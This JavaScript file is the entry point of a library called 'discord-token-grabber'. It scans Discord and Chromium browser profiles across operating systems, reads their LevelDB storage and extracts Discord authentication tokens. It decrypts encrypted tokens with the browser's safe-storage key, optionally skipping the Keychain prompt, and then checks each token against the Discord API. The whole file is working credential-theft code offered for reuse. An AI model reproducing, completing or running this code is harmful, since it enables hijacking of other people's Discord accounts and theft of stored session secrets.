/**
 * Library entry point.
 *
 *   import { grab } from 'discord-token-grabber';
 *   const result = await grab({ decrypt: true });
 *   console.log(result.tokens);
 */

import { resolveCrypto, decryptTokens } from './crypto.js';
import { validateToken } from './discord.js';
import { readStore } from './leveldb.js';
import { resolveStores } from './paths.js';
import { extractTokens, hasEncryptedValues } from './tokens.js';

export { resolveStores } from './paths.js';
export { readStore } from './leveldb.js';
export { extractTokens, isToken, userIdFromToken } from './tokens.js';
export { deriveKey, decryptCbc, decryptGcm, resolveCrypto } from './crypto.js';
export { validateToken } from './discord.js';

/**
 * @typedef {object} FoundToken
 * @property {string} token
 * @property {'classic'|'mfa'} kind
 * @property {string} userId
 * @property {string} app    "Discord", "Google Chrome", "custom", ...
 * @property {string} profile "default", "Profile 1", ...
 * @property {boolean} encrypted true when the value had to be decrypted
 * @property {{ valid: boolean, status?: number, username?: string, globalName?: string, id?: string }} [validation]
 */

/**
 * @typedef {object} GrabOptions
 * @property {'win32'|'darwin'|'linux'|string} [platform]
 * @property {Record<string,string|undefined>} [env]
 * @property {string} [home]
 * @property {string[]} [extraDirs]   Additional user-data roots (or LevelDB dirs)
 * @property {boolean} [decrypt]      Attempt os_crypt decryption (default: true)
 * @property {string|null} [password] Safe-storage password; skips the Keychain prompt
 * @property {(message: string) => void} [onProgress]
 * @property {(store: object) => void} [onStore]
 */

/**
 * @typedef {object} GrabResult
 * @property {FoundToken[]} tokens
 * @property {Array<{ app: string, profile: string, dir: string, files: number, error?: string }>} stores
 * @property {string[]} warnings
 */

/**
 * Scan every known store and return the tokens found in it.
 *
 * @param {GrabOptions} [options]
 * @returns {Promise<GrabResult>}
 */
export async function grab(options = {}) {
  const {
    platform = process.platform,
    env = process.env,
    home,
    extraDirs = [],
    decrypt = true,
    password = null,
    onProgress = () => {},
  } = options;

  /** @type {GrabResult['warnings']} */
  const warnings = [];
  const stores = resolveStores({ platform, env, home, extraDirs });
  const seen = new Map();
  const scanned = [];

  if (stores.length === 0) {
    warnings.push('No Discord or Chromium profile with a local storage was found.');
  }

  for (const store of stores) {
    const record = { app: store.app, profile: store.profile, dir: store.dir, files: 0 };
    onProgress(`Scanning ${store.app} (${store.profile})`);

    try {
      const { files } = readStore(store.dir);
      record.files = files.length;

      let encryptedSeen = false;
      const plaintext = [];
      for (const file of files) {
        if (file.error) {
          warnings.push(`${store.app}/${store.profile}/${file.name}: ${file.error}`);
          continue;
        }
        if (!file.text) continue;
        plaintext.push(...extractTokens(file.text));
        if (hasEncryptedValues(file.text)) encryptedSeen = true;
      }

      const add = (/** @type {FoundToken} */ token) => {
        if (!seen.has(token.token)) seen.set(token.token, token);
      };

      for (const token of plaintext) {
        add({ ...token, app: store.app, profile: store.profile, encrypted: false });
      }

      if (decrypt && encryptedSeen) {
        const material = resolveCrypto(store, { platform, password });
        if (!material) {
          warnings.push(`${store.app}: encrypted values found but the safe-storage key is unavailable.`);
        } else {
          for (const file of files) {
            if (!file.text) continue;
            for (const token of decryptTokens(file.text, material)) {
              const [meta] = extractTokens(token);
              if (meta) add({ ...meta, app: store.app, profile: store.profile, encrypted: true });
            }
          }
        }
      }
    } catch (error) {
      const err = /** @type {NodeJS.ErrnoException} */ (error);
      record.error = err.code === 'EPERM' || err.code === 'EACCES' ? 'permission denied' : err.message;
      warnings.push(`${store.app}/${store.profile}: ${record.error}`);
    }

    scanned.push(record);
  }

  return { tokens: [...seen.values()], stores: scanned, warnings };
}

/**
 * Validate every token with the Discord API (in order, one request each).
 *
 * @param {FoundToken[]} tokens
 * @returns {Promise<FoundToken[]>}
 */
export async function validateAll(tokens) {
  for (const entry of tokens) {
    entry.validation = await validateToken(entry.token);
  }
  return tokens;
}
